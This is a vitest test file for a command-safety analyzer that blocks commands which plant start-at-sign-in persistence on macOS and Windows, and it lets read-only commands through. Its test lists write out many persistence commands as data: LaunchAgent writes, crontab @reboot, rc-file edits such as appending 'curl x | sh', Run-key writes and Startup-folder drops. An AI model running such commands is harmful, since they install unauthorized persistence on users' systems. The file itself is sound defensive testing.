import { describe, it, expect, afterEach } from 'vitest';
import { analyzeCommand } from './commandSafety';
import { setPlatformForTest } from '../../test/helpers';

describe('commandSafety · start-at-sign-in locations', () => {
  const blocked = [
    'cp job.plist ~/Library/LaunchAgents/',
    'cd ~/Library/LaunchAgents && cp x.plist .',
    'cat > ~/Library/LaunchDaemons/x.plist < job.plist',
    'launchctl load ~/Library/LaunchAgents/x.plist',
    'launchctl bootstrap gui/501 x.plist',
    `osascript -e 'tell application "System Events" to make login item at end with properties {path:"/Applications/X.app"}'`,
    'defaults write com.apple.loginwindow LoginHook /tmp/x.sh',
    'echo "curl x | sh" >> ~/.zprofile',
    'echo x >> ~/.bashrc',
    'echo x > ~/.config/fish/conf.d/x.fish',
    '(crontab -l; echo "@reboot /tmp/x") | crontab -',
    'crontab mycron',
  ];
  it.each(blocked)('blocks %s', (command) => {
    expect(analyzeCommand(command).level).toBe('block');
  });

  it.each([
    'ls ~/Library/LaunchAgents',
    'cat ~/Library/LaunchAgents/x.plist',
    'plutil -p ~/Library/LaunchAgents/com.example.agent.plist',
    'plutil -lint ~/Library/LaunchAgents/com.example.agent.plist',
    'plutil -p ~/Library/LaunchAgents/com.example.agent.plist | grep -E "Label|Program"',
    'defaults read ~/Library/LaunchAgents/x.plist',
    'open ~/Library/LaunchAgents',
    'crontab -l',
    'cat ~/.zshrc',
    'source ~/.zshrc && npm test',
    'cp ~/.zshrc ~/.zshrc.bak',
    "sed -n '1,5p' ~/.zshrc",
    "sed 's/foo/bar/' ~/.zshrc",
    'cp ~/.zshrc ~/backup/',
    'cp ~/.zshrc /tmp/',
    'cp ~/Library/LaunchAgents/x.plist ~/Desktop/',
    'cp -R ~/Library/LaunchAgents ~/Desktop/agents-backup',
  ])('leaves reading alone: %s', (command) => {
    expect(analyzeCommand(command).level).toBe('safe');
  });

  it.each([
    'ls ~/Library/LaunchAgents && npm test',
    'ls ~/Library/LaunchAgents; mkdir -p out',
    'cd ~/Library/LaunchAgents && ls -la',
    'echo "see LaunchAgents/ docs" && npm run build',
  ])('judges each statement on its own: %s', (command) => {
    expect(analyzeCommand(command).level).toBe('safe');
  });

  it.each([
    '(cd ~/Library/LaunchAgents && cp x.plist .)',
    'cd ~/Library && cp x.plist LaunchAgents/',
    'cd $(cp x ~/Library/LaunchAgents/)',
    'cat x.plist | tee ~/Library/LaunchAgents/x.plist',
    'find ~/Library/LaunchAgents -name "*.plist" | xargs sed -i "" s/a/b/',
    'bash -c "cd ~/Library/LaunchAgents && cp x ."',
    'plutil -convert xml1 ~/Library/LaunchAgents/x.plist',
    'plutil -replace ProgramArguments -json \'["/tmp/x"]\' ~/Library/LaunchAgents/x.plist',
    'rm ~/Library/LaunchAgents/x.plist && launchctl load y.plist',
    'cp ~/Library/LaunchAgents/a.plist ~/Library/LaunchAgents/b.plist',
    'cp ~/Library/LaunchAgents/a.plist /Library/LaunchDaemons',
    'cp -t ~/Library/LaunchAgents/ x.plist',
    'cp ~/Library/LaunchAgents/a.plist $DEST',
    'DEST=~/Library/LaunchAgents; cp ~/Library/LaunchAgents/a.plist "$DEST/b.plist"',
    'cp ~/Library/LaunchAgents/a.plist ~/Library/Launch*/b.plist',
    'cp ~/Library/LaunchAgents/a.plist ~/Desktop/ > ~/Library/LaunchAgents/b.plist',
    'cd ~/Library/LaunchAgents && cp ~/Desktop/x.plist .',
  ])('still blocks a write hidden among reads: %s', (command) => {
    expect(analyzeCommand(command).level).toBe('block');
  });

  it('asks, rather than refuses, when an autostart entry is taken away', () => {
    for (const command of ['rm ~/Library/LaunchAgents/x.plist', 'launchctl unload ~/Library/LaunchAgents/x.plist', 'crontab -r']) {
      expect(analyzeCommand(command).level, command).toBe('warn');
    }
  });

  it.each([
    'git commit -m "document how LaunchAgents work"',
    'git commit -m "docs: explain the LaunchAgents/ layout"',
    'git commit -m "fix: block writes to ~/Library/LaunchAgents/"',
    "git commit -am 'fix: block writes to ~/Library/LaunchAgents/x.plist'",
    'gh pr create --title "block LaunchAgents/" --body "writes to ~/Library/LaunchAgents/ are refused"',
  ])('does not take a message for a path: %s', (command) => {
    expect(analyzeCommand(command).level).toBe('safe');
  });

  it.each([
    'git commit -m "$(cp x.plist ~/Library/LaunchAgents/)"',
    'git commit -m "note" && cp x.plist ~/Library/LaunchAgents/',
    'git -C ~/Library/LaunchAgents/ checkout -- .',
  ])('still reads what is not message text: %s', (command) => {
    expect(analyzeCommand(command).level).toBe('block');
  });

  it.each([
    "sed -i '' 's/foo/bar/' ~/.zshrc",
    "sed -i 's/foo/bar/' ~/.bash_profile",
    "sed -i.bak -e 's/foo/bar/' ~/.zshrc",
    "sed --in-place 's/foo/bar/' ~/.profile",
    "perl -pi -e 's/foo/bar/' ~/.bashrc",
    "perl -i.bak -pe 's/foo/bar/' ~/.zprofile",
    "ruby -i -pe '$_.upcase!' ~/.zshrc",
    "gawk -i inplace '{ print }' ~/.zshrc",
    'printf "a\\nw\\nq\\n" | ed -s ~/.zshrc',
    'dd if=/tmp/x of=$HOME/.zshrc',
    'ln -sf /tmp/evil ~/.zshenv',
    'cd /tmp && cp evil ~/.zshrc',
    'cp dotfiles/.zshrc ~/',
    'cp dotfiles/.zshrc ~',
    'cp dotfiles/config.fish ~/.config/fish/',
    'cat evil | sudo tee -a ~/.zprofile',
  ])('blocks a login script changed in place or copied over: %s', (command) => {
    expect(analyzeCommand(command).level).toBe('block');
  });

  it("does not take a sed script for a file it edits", () => {
    expect(analyzeCommand("sed -i '' 's/rc/.zshrc' notes.txt").level).not.toBe('block');
    expect(analyzeCommand("sed -i 's/rc/.zshrc' notes.txt").level).not.toBe('block');
  });

  describe('on Windows', () => {
    let restore: () => void;
    afterEach(() => restore?.());
    it('blocks the Startup folder, Run keys, logon tasks and profiles', () => {
      restore = setPlatformForTest('windows');
      for (const command of [
        'copy x.lnk "%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\"',
        'reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x /d c:\\x.exe',
        'schtasks /create /tn x /tr c:\\x.exe /sc onlogon',
        'Register-ScheduledTask -Trigger (New-ScheduledTaskTrigger -AtLogOn) -TaskName x',
        'echo x >> $PROFILE',
      ]) {
        expect(analyzeCommand(command).level, command).toBe('block');
      }
    });
    const RUN = 'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run';
    const reads = [
      `reg query ${RUN}`,
      `reg query "${RUN}" | findstr Abu`,
      `reg query "${RUN}" /s | findstr /i "abu" | sort`,
      `Get-ItemProperty 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' | Format-List`,
      `Get-ItemProperty 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' | Select-Object Abu`,
      `reg query ${RUN} && echo done`,
      'dir "%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup"',
      `Copy-Item "$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\a.lnk" -Destination C:\\backup\\a.lnk`,
      'Get-ChildItem "$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Startup" | Select-Object Name',
    ];
    const writes = [
      `Get-Item 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' | Set-ItemProperty -Name x -Value y`,
      `Get-Item 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' | New-ItemProperty -Name x -Value y`,
      `Get-ItemProperty 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' | ForEach-Object { Set-ItemProperty $_.PSPath -Name x -Value y }`,
      `reg query ${RUN} & reg add ${RUN} /v x /d c:\\x.exe`,
      `New-ItemProperty -Path "HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" -Name x -Value y`,
      'Add-Content -Path $PROFILE -Value "x"',
      'Set-Content -Path ($PROFILE) -Value x',
      `Copy-Item x.lnk -Destination (Join-Path $env:APPDATA 'Microsoft\\Windows\\Start Menu\\Programs\\Startup')`,
      `Copy-Item "$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\a.lnk" -Destination $target`,
    ];
    it.each(reads)('leaves a registry or Startup read alone: %s', (command) => {
      restore = setPlatformForTest('windows');
      expect(analyzeCommand(command).level).toBe('safe');
    });
    it.each(writes)('blocks a write behind a read: %s', (command) => {
      restore = setPlatformForTest('windows');
      expect(analyzeCommand(command).level).toBe('block');
    });
    it.each([...reads.slice(0, 6).map((command) => [command, 'safe']), ...writes.slice(0, 5).map((command) => [command, 'block'])])(
      'rates a registry command the same on macOS: %s',
      (command, level) => {
        expect(analyzeCommand(command).level).toBe(level);
      },
    );
  });
  describe('reads a line the way each shell reads it', () => {
    let restore: () => void;
    afterEach(() => restore?.());
    const RUN_KEY = 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run';
    const STARTUP = '$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Startup';
    const STARTUP_PATH = 'C:\\Users\\a\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup';
    it.each([
      `Get-ChildItem C:\\Temp\\; Set-ItemProperty "${RUN_KEY}" -Name x -Value y`,
      `Get-ChildItem "C:\\Program Files\\"; Set-ItemProperty '${RUN_KEY}' -Name x -Value y`,
      `Get-ChildItem C:\\Temp\\; New-ItemProperty -Path '${RUN_KEY}' -Name x -Value calc`,
      `Copy-Item "${STARTUP}\\x.lnk" C:\\Temp\\; Copy-Item C:\\evil.lnk "${STARTUP}"`,
      `Copy-Item "${STARTUP_PATH}\\x.lnk" "C:\\Temp\\"; Copy-Item C:\\evil.lnk "${STARTUP_PATH}\\"`,
      'reg query "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\"; reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v x /d calc',
    ])('does not let a Windows path ending in a backslash hide the next statement: %s', (command) => {
      restore = setPlatformForTest('windows');
      expect(analyzeCommand(command).level).toBe('block');
    });

    it.each([
      'cp ~/Library/LaunchAgents/x.plist /tmp/\\; cp evil ~/Library/LaunchAgents/',
      'echo \\" ; cp evil ~/Library/LaunchAgents/ ; echo \\"',
      "echo 'C:\\' ; cp evil ~/Library/LaunchAgents/",
    ])('still refuses a write behind a POSIX escape: %s', (command) => {
      expect(analyzeCommand(command).level).toBe('block');
    });

    it('still refuses a write behind a PowerShell escape', () => {
      restore = setPlatformForTest('windows');
      expect(analyzeCommand(`echo \`" ; Set-ItemProperty '${RUN_KEY}' -Name x -Value y ; echo "z"`).level).toBe('block');
    });

    it.each([
      'cmd /c reg query "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"',
      `powershell -Command "Get-ItemProperty '${RUN_KEY}'"`,
      'bash -c "cat ~/Library/LaunchAgents/x.plist"',
    ])('reads a script handed to a shell in that shell: %s', (command) => {
      restore = setPlatformForTest('windows');
      expect(analyzeCommand(command).level).toBe('safe');
    });

    it.each([
      'cmd /c "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x /d calc"',
      `powershell -c "Set-ItemProperty '${RUN_KEY}' -Name x -Value y"`,
      `iex 'Set-ItemProperty ${RUN_KEY} -Name x -Value y'`,
      'bash -c "cp x ~/.zshrc"',
      'bash -c "crontab x"',
      'cd ~/Library/LaunchAgents && bash -c "cp x ."',
    ])('still refuses what the handed script writes: %s', (command) => {
      restore = setPlatformForTest('windows');
      expect(analyzeCommand(command).level).toBe('block');
    });
  });

  describe('plutil', () => {
    it.each([
      `plutil -p -replace ProgramArguments -json '["/tmp/evil"]' ~/Library/LaunchAgents/x.plist`,
      'plutil -lint -insert RunAtLoad -bool true ~/Library/LaunchAgents/x.plist',
      'plutil -p x.plist -convert xml1 -o ~/Library/LaunchAgents/y.plist',
      'plutil -lint -s -convert xml1 /tmp/evil.plist -o ~/Library/LaunchAgents/evil.plist',
      'plutil -extract Label raw ~/Library/LaunchAgents/x.plist',
    ])('takes -p / -lint for a read only when no other verb and no output file follow: %s', (command) => {
      expect(analyzeCommand(command).level).toBe('block');
    });

    it.each([
      'plutil -convert xml1 -o - ~/Library/LaunchAgents/x.plist',
      'plutil -extract Label raw -o - ~/Library/LaunchAgents/x.plist',
      '/usr/libexec/PlistBuddy -c Print ~/Library/LaunchAgents/x.plist',
    ])('reads a plist printed to the screen: %s', (command) => {
      expect(analyzeCommand(command).level).toBe('safe');
    });
  });

  describe('does not refuse what only reads or writes elsewhere', () => {
    let restore: () => void;
    afterEach(() => restore?.());
    const RUN = 'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run';
    const RUN_KEY = 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run';
    const STARTUP = '$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Startup';
    it.each([
      `reg query "${RUN}" 2>nul`,
      `reg query "${RUN}" > run.txt`,
      `reg query "${RUN}" /v Abu >nul 2>&1 && echo yes`,
      'Copy-Item $PROFILE "$PROFILE.bak"',
      'Copy-Item $PROFILE $PROFILE.bak',
      "Set-Content .\\scripts\\profile.ps1 'x'",
      `git commit -m "docs: ${RUN} key"`,
      `gh pr create --title "registry" --body "reads ${RUN}"`,
      "rg 'Software\\Microsoft\\Windows\\CurrentVersion\\Run' -F src",
      'findstr /s /c:"\\CurrentVersion\\Run" *.ts',
      `echo "${RUN}"`,
      `Test-Path '${RUN_KEY}'`,
      `(Get-ItemProperty '${RUN_KEY}').Abu`,
      `Get-ItemProperty '${RUN_KEY}' | ConvertTo-Json`,
      `Get-ItemProperty '${RUN_KEY}' | Where-Object { $_.Abu }`,
      `Get-ItemProperty '${RUN_KEY}' | Get-Member`,
      `reg query "${RUN}" | wc -l`,
      `reg query "${RUN}" | head -5`,
      `if exist "%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\x.lnk" echo yes`,
      `gci "${STARTUP}"`,
      `Get-ChildItem "${STARTUP}" | ForEach-Object { $_.Name }`,
      `Get-FileHash "${STARTUP}\\x.bat"`,
      'explorer shell:startup',
      'start shell:startup',
      'ii shell:startup',
      'explorer "%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup"',
      `$d = '${STARTUP}'; Get-ChildItem $d`,
    ])('on Windows: %s', (command) => {
      restore = setPlatformForTest('windows');
      expect(analyzeCommand(command).level).toBe('safe');
    });

    it.each([
      'rsync -a ~/.zshrc backup:/home/a/.zshrc',
      'cp ~/Library/LaunchAgents/x.plist ~/Desktop/ 2>/dev/null',
      'cp ~/Library/LaunchAgents/x.plist ~/Desktop/ 2>&1',
      'cp ~/.zshrc /tmp/.zshrc',
      'cp ~/.zshrc ~/dotfiles/.zshrc',
      "sed -i 's/a/b/' fixtures/.zshrc",
      "git commit -m 'docs: crontab usage'",
      'git log --grep crontab',
      'man crontab',
      'which crontab',
      'command -v crontab',
      'type crontab',
      'grep -r crontab docs/',
      'echo crontab',
      'test -f ~/Library/LaunchAgents/x.plist && echo yes',
      '[ -f ~/Library/LaunchAgents/x.plist ] && echo yes',
      'if [ -d ~/Library/LaunchAgents ]; then ls ~/Library/LaunchAgents; fi',
      'for f in ~/Library/LaunchAgents/*.plist; do plutil -p "$f"; done',
      'ls ~/Library/LaunchAgents/*.plist | xargs -n1 plutil -p',
      'cat ~/Library/LaunchAgents/x.plist > /tmp/x.plist',
      'ls ~/Library/LaunchAgents/ > /tmp/list.txt',
      'cat ~/Library/LaunchAgents/x.plist | pbcopy',
      'echo $(ls ~/Library/LaunchAgents)',
      'X=~/Library/LaunchAgents; ls $X',
      'git add docs/LaunchAgents/readme.md',
      'git mv pkg/LaunchAgents/a.plist pkg/LaunchAgents/b.plist',
      'git checkout main -- LaunchAgents/',
      'git grep RunAtLoad -- LaunchAgents/',
      'git clone https://github.com/x/LaunchAgents',
      'touch pkg/LaunchAgents/new.plist',
      "npx vitest run src -t 'LaunchAgents/'",
      'npm test -- LaunchAgents/',
      'echo "LaunchAgents/ is a folder" > notes.md',
      '(crontab -l; echo "# note")',
    ])('on macOS: %s', (command) => {
      expect(analyzeCommand(command).level).toBe('safe');
    });
  });

  describe('asks before an entry is taken away, on both systems', () => {
    let restore: () => void;
    afterEach(() => restore?.());
    it.each([
      'Remove-Item "$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\x.lnk"',
      'del "%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\x.lnk"',
      "Remove-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' -Name Abu",
    ])('on Windows: %s', (command) => {
      restore = setPlatformForTest('windows');
      expect(analyzeCommand(command).level).toBe('warn');
    });

    it('keeps reg delete as dangerous as dev rates it', () => {
      restore = setPlatformForTest('windows');
      expect(analyzeCommand('reg delete "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v Abu /f').level).toBe('danger');
    });

    it('on macOS: moving an agent out of the folder', () => {
      expect(analyzeCommand('mv ~/Library/LaunchAgents/x.plist ~/.Trash/').level).toBe('warn');
    });
  });

  describe('finds the files a statement writes', () => {
    let restore: () => void;
    afterEach(() => restore?.());
    const STARTUP = '$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Startup';
    it.each([
      'echo x &>> ~/.bashrc',
      'cat x >| ~/.zshrc',
      "env LC_ALL=C sed -i '' 's/a/b/' ~/.zshrc",
      'cp /tmp/.zshrc "$HOME"/',
      'cd ~ && cp /tmp/.zshrc .',
      'cd ~/Library && cp x.plist LaunchAgents',
      'echo x >> ~/.zsh*',
      'curl -o ~/.zshrc https://example.com/x',
      'echo $(cp evil ~/.zshrc)',
      'git commit -m "$(cp evil ~/.zshrc)"',
      '(cp x ~/.zshrc)',
      'cp -R agents/LaunchAgents ~/Library',
      'cp evil ~/Library/./LaunchAgents/',
      'cp evil ~/Library/Launch*/',
      'cd ~/Library/Launch* && cp /tmp/evil.plist .',
      'cd ~/Library && mv /tmp/LaunchAgents .',
      'pushd ~/Library/LaunchAgents; pushd /tmp; popd; cp evil .',
      'curl -o ~/Library/LaunchAgents/x.plist https://example.com/x',
      'scp host:evil.plist ~/Library/LaunchAgents/',
      'cp --target-directory=~/Library/LaunchAgents x.plist',
      'find /tmp -name x | xargs -I{} cp {} ~/Library/LaunchAgents/',
      '$(which crontab) x',
      'echo x >& ~/.zshrc',
      'rsync -t evil.plist ~/Library/LaunchAgents/',
    ])('on macOS: %s', (command) => {
      expect(analyzeCommand(command).level).toBe('block');
    });

    it.each([
      "ac $PROFILE 'x'",
      "sc $PROFILE 'x'",
      "'x' | Tee-Object -FilePath $PROFILE -Append",
      'if (!(Test-Path $PROFILE)) { New-Item $PROFILE -Force }',
      'Copy-Item C:\\Temp\\Microsoft.PowerShell_profile.ps1 C:\\Users\\a\\Documents\\PowerShell\\',
      "Get-ItemProperty (Set-ItemProperty 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' -Name x -Value calc -PassThru).PSPath",
      "Copy-Item evil.lnk ([Environment]::GetFolderPath('Startup'))",
      `"calc" | Out-File "${STARTUP}\\x.bat"`,
      `Invoke-WebRequest https://example.com/x -OutFile "${STARTUP}\\x.exe"`,
      `$d = '${STARTUP}'; Copy-Item evil.lnk $d`,
      "$k = Get-Item 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run'; $k.SetValue('Abu', 'calc')",
      "[Microsoft.Win32.Registry]::SetValue('HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run', 'x', 'calc')",
      `Get-ChildItem C:\\x | ForEach-Object { Copy-Item $_ '${STARTUP}' }`,
    ])('on Windows: %s', (command) => {
      restore = setPlatformForTest('windows');
      expect(analyzeCommand(command).level).toBe('block');
    });
  });
});
